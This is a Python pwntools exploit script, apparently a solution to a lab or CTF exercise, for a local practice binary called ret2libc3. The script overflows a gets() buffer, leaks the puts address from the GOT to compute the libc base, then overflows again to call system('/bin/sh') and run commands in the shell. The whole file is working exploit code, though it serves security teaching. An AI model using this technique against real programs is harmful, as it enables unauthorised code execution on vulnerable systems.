#!/usr/bin/env python3
# 实验2A - ret2libc3
# 漏洞: gets(buf) 溢出；程序既无 system@plt 也无 "/bin/sh"
# 利用: puts(puts@got) 泄露 libc 地址 -> 算 libc 基址 -> 二次溢出调用 system("/bin/sh")
from pwn import *

context(arch='i386', os='linux', log_level='info')

CHALL = '/home/momoi/lab2a/challenges/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc3'
LIBC_PATH = '/lib/i386-linux-gnu/libc.so.6'   # 本地 Ubuntu 22.04 / glibc 2.35 (i386)

libc     = ELF(LIBC_PATH, checksec=False)
puts_plt = 0x08048460
puts_got = 0x0804a018
main     = 0x08048618
RET_GADGET = 0x08048406   # ret，仅用于对齐 system 入口的栈

p = process('./ret2libc3', cwd=CHALL)

# 第一轮: 泄露 puts 的真实地址，然后返回 main 重新读入
payload1  = b'A' * 112
payload1 += p32(puts_plt) + p32(main) + p32(puts_got)

p.recvuntil(b'Can you find it !?')
p.sendline(payload1)
leak = u32(p.recv(4))
log.success('puts@libc = %#x' % leak)

libc_base = leak - libc.sym['puts']
system    = libc_base + libc.sym['system']
binsh     = libc_base + next(libc.search(b'/bin/sh'))
log.success('libc_base = %#x, system = %#x, binsh = %#x' % (libc_base, system, binsh))

# 第二轮: system("/bin/sh")
# 注意: 第二次进入 main 时，buf 到返回地址的偏移是 104（gdb 实测 ebp+4-buf=0x68），
#       比第一次少 8 字节；再垫一个 ret 把 system 入口的 esp 调到 12 (mod 16)
p.recvuntil(b'Can you find it !?')
payload2  = b'A' * 104
payload2 += p32(RET_GADGET)
payload2 += p32(system) + p32(0xdeadbeef) + p32(binsh)
p.sendline(payload2)
sleep(0.5)
p.sendline(b'echo "[+] PWNED by ret2libc3"; id; exit')
print(p.recvall(timeout=3).decode('latin-1', errors='replace'))
